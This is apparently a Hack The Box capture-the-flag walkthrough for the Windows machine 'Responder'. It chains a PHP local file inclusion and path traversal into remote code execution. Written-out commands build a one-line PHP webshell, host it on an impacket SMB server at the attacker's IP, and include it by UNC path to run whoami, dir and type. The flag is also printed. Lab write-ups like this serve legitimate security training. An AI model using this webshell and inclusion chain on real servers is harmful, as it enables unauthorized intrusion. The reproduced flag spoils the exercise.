# Hack The Box — Responder Walkthrough

**Machine:** Responder  
**OS:** Windows  
**Difficulty:** Very Easy  
**Target IP:** 10.129.167.22  
**Attack IP:** 10.10.14.56  
**Flag:** `ea81b7afddd03efaa0945333ed147fac`

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Local File Inclusion Discovery](#2-local-file-inclusion-discovery)
3. [Source Code Analysis](#3-source-code-analysis)
4. [Reading System Files via Path Traversal](#4-reading-system-files-via-path-traversal)
5. [UNC Path Injection — Setting Up the SMB Server](#5-unc-path-injection--setting-up-the-smb-server)
6. [Remote Code Execution](#6-remote-code-execution)
7. [Flag Capture](#7-flag-capture)
8. [Attack Chain Summary](#8-attack-chain-summary)

---

## 1. Reconnaissance

Scan the target to discover open ports and running services.

### Command (terminal):

```bash
nmap -sC -sV 10.129.167.22
```

**Screenshot:** TERMINAL — show the nmap output with open ports.

![IMAGE HERE — TERMINAL: nmap scan results showing ports 80 (Apache), 5985 (WinRM), 7680]

### Results

| Port | Service | Version |
|------|---------|---------|
| 80/tcp | HTTP | Apache 2.4.52 (Win64) PHP/8.1.1 |
| 5985/tcp | WinRM | Microsoft Windows Remote Management |
| 7680/tcp | pando-pub | |

---

## 2. Local File Inclusion Discovery

### Step 1: Add unika.htb to hosts file

### Command (terminal):

```bash
echo "10.129.167.22 unika.htb" | sudo tee -a /etc/hosts
```

**Screenshot:** TERMINAL — showing the command output (no errors).

![IMAGE HERE — TERMINAL: adding unika.htb to /etc/hosts]

### Step 2: Test the language selector

### Command (terminal):

```bash
curl -s --resolve "unika.htb:80:10.129.167.22" -H "Host: unika.htb" "http://unika.htb/?page=english.html"
```

**Screenshot:** TERMINAL — showing the HTML content of english.html loaded via curl.

![IMAGE HERE — TERMINAL: curl output showing english.html content]

### Step 3: Open in browser (optional)

Type in the browser URL bar: `http://unika.htb/`

**Screenshot:** BROWSER — showing the webpage loaded.

![IMAGE HERE — BROWSER: unika.htb homepage showing language selection]

### Step 4: Test with a non-existent file (confirms LFI)

### Command (terminal):

```bash
curl -s --resolve "unika.htb:80:10.129.167.22" -H "Host: unika.htb" "http://unika.htb/?page=nonexistent.html"
```

**Screenshot:** TERMINAL — showing the PHP warning that reveals the file path.

![IMAGE HERE — TERMINAL: PHP warning showing C:\xampp\htdocs\index.php — confirms include() is processing our input]

---

## 3. Source Code Analysis

Read the source code of `index.php` using `php://filter`.

### Command (terminal):

```bash
curl -s --resolve "unika.htb:80:10.129.167.22" -H "Host: unika.htb" "http://unika.htb/?page=php://filter/convert.base64-encode/resource=index.php" | base64 -d
```

**Screenshot:** TERMINAL — showing the decoded PHP source code with the vulnerable `include($_GET['page'])` line.

![IMAGE HERE — TERMINAL: PHP source code showing include($_GET['page']) on line 11]

### Vulnerable Code

```php
<?php
$domain = "unika.htb";
if($_SERVER['SERVER_NAME'] != $domain) {
  echo '<meta http-equiv="refresh" content="0;url=http://unika.htb/">';
  die();
}
if(!isset($_GET['page'])) {
  include("./english.html");
}
else {
  include($_GET['page']);   // <-- LFI vulnerability
}
?>
```

---

## 4. Reading System Files via Path Traversal

### 4.1 Read Windows System File (win.ini)

### Command (terminal):

```bash
curl -s --resolve "unika.htb:80:10.129.167.22" -H "Host: unika.htb" "http://unika.htb/?page=../../Windows/win.ini"
```

**Screenshot:** TERMINAL — showing the content of C:\Windows\win.ini.

![IMAGE HERE — TERMINAL: win.ini content — [fonts], [extensions], [files], [Mail] sections]

### 4.2 Read Apache Error Log

### Command (terminal):

```bash
curl -s --resolve "unika.htb:80:10.129.167.22" -H "Host: unika.htb" "http://unika.htb/?page=../../xampp/apache/logs/error.log"
```

**Screenshot:** TERMINAL — showing the error log entries (Apache version, previous UNC attempts).

![IMAGE HERE — TERMINAL: Apache error log showing server details and prior UNC path injection attempts]

---

## 5. UNC Path Injection — Setting Up the SMB Server

On Windows, PHP's `include()` accepts UNC paths: `\\server\share\file`. We host a PHP webshell on an SMB share and include it.

### 5.1 Create the PHP Webshell

### Command (terminal):

```bash
mkdir -p /tmp/smb
echo '<?php system($_GET["cmd"]); ?>' > /tmp/smb/shell.txt
```

**Screenshot:** TERMINAL — showing the commands and the created file.

![IMAGE HERE — TERMINAL: creating /tmp/smb/ directory and shell.txt file]

### 5.2 Set Up Port Forwarding with socat

### Command (terminal):

```bash
socat TCP-LISTEN:445,fork,reuseaddr TCP:127.0.0.1:8445 &
```

**Screenshot:** TERMINAL — no output expected, just runs in background.

![IMAGE HERE — TERMINAL: running socat to forward port 445 to 8445]

### 5.3 Start the SMB Server

### Command (terminal) — THIS ONE STAYS RUNNING:

```bash
impacket-smbserver -ip 0.0.0.0 -port 8445 -smb2support share /tmp/smb
```

**Screenshot:** TERMINAL — showing the SMB server running and listening for connections.

![IMAGE HERE — TERMINAL: impacket-smbserver running, showing "Config file parsed" or listening message]

> ⚠️ **Keep this terminal open.** The SMB server must stay running for the exploit to work.

---

## 6. Remote Code Execution

Now we include our webshell via the UNC path. Open a **new terminal** for these commands (keep SMB server running).

### 6.1 Verify RCE — whoami

### Command (terminal):

```bash
curl -s --resolve "unika.htb:80:10.129.167.22" -H "Host: unika.htb" "http://unika.htb/?page=%5C%5C10.10.14.56%5Cshare%5Cshell.txt&cmd=whoami"
```

**Screenshot:** TERMINAL — showing `responder\administrator`.

![IMAGE HERE — TERMINAL: RCE output showing "responder\administrator"]

### 6.2 List Users

### Command (terminal):

```bash
curl -s --resolve "unika.htb:80:10.129.167.22" -H "Host: unika.htb" "http://unika.htb/?page=%5C%5C10.10.14.56%5Cshare%5Cshell.txt&cmd=dir+C:\Users"
```

**Screenshot:** TERMINAL — showing user directories (Administrator, mike, Public).

![IMAGE HERE — TERMINAL: directory listing of C:\Users showing Administrator, mike, Public]

### 6.3 System Info (optional)

### Command (terminal):

```bash
curl -s --resolve "unika.htb:80:10.129.167.22" -H "Host: unika.htb" "http://unika.htb/?page=%5C%5C10.10.14.56%5Cshare%5Cshell.txt&cmd=systeminfo"
```

**Screenshot:** None needed unless you want to show full system info.

---

## 7. Flag Capture

### 7.1 Check Administrator's Desktop

### Command (terminal):

```bash
curl -s --resolve "unika.htb:80:10.129.167.22" -H "Host: unika.htb" "http://unika.htb/?page=%5C%5C10.10.14.56%5Cshare%5Cshell.txt&cmd=dir+C:\Users\Administrator\Desktop"
```

**Screenshot:** TERMINAL — showing empty directory.

![IMAGE HERE — TERMINAL: Administrator Desktop showing 0 files]

### 7.2 Check mike's Desktop

### Command (terminal):

```bash
curl -s --resolve "unika.htb:80:10.129.167.22" -H "Host: unika.htb" "http://unika.htb/?page=%5C%5C10.10.14.56%5Cshare%5Cshell.txt&cmd=dir+C:\Users\mike\Desktop"
```

**Screenshot:** TERMINAL — showing flag.txt (32 bytes).

![IMAGE HERE — TERMINAL: mike's Desktop showing flag.txt, 32 bytes]

### 7.3 Read the Flag

### Command (terminal):

```bash
curl -s --resolve "unika.htb:80:10.129.167.22" -H "Host: unika.htb" "http://unika.htb/?page=%5C%5C10.10.14.56%5Cshare%5Cshell.txt&cmd=type+C:\Users\mike\Desktop\flag.txt"
```

**Screenshot:** TERMINAL — showing the flag.

![IMAGE HERE — TERMINAL: flag output — ea81b7afddd03efaa0945333ed147fac]

### Flag:

```
ea81b7afddd03efaa0945333ed147fac
```

---

## 8. Attack Chain Summary

```
┌─────────────────────────────────────────────────────────┐
│  1. LFI Discovery                                       │
│     http://unika.htb/?page=english.html                 │
│     → include($_GET['page']) without sanitization       │
└─────────────────────────┬───────────────────────────────┘
                          ▼
┌─────────────────────────────────────────────────────────┐
│  2. UNC Path Injection                                  │
│     Windows PHP accepts \\server\share\file paths       │
│     → SMB connection to attacker machine                │
└─────────────────────────┬───────────────────────────────┘
                          ▼
┌─────────────────────────────────────────────────────────┐
│  3. SMB Server + Webshell                               │
│     impacket-smbserver hosting shell.txt                │
│     → <?php system($_GET["cmd"]); ?>                    │
└─────────────────────────┬───────────────────────────────┘
                          ▼
┌─────────────────────────────────────────────────────────┐
│  4. Remote Code Execution                               │
│     curl ... &cmd=whoami                                │
│     → responder\administrator                           │
└─────────────────────────┬───────────────────────────────┘
                          ▼
┌─────────────────────────────────────────────────────────┐
│  5. Flag                                                │
│     C:\Users\mike\Desktop\flag.txt                      │
│     → ea81b7afddd03efaa0945333ed147fac                  │
└─────────────────────────────────────────────────────────┘
```

### Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning |
| `curl` | HTTP requests for LFI exploitation |
| `socat` | Port forwarding (445 → 8445) |
| `impacket-smbserver` | SMB server hosting PHP webshell |

---

*Writeup by Gentle AI — July 2026*
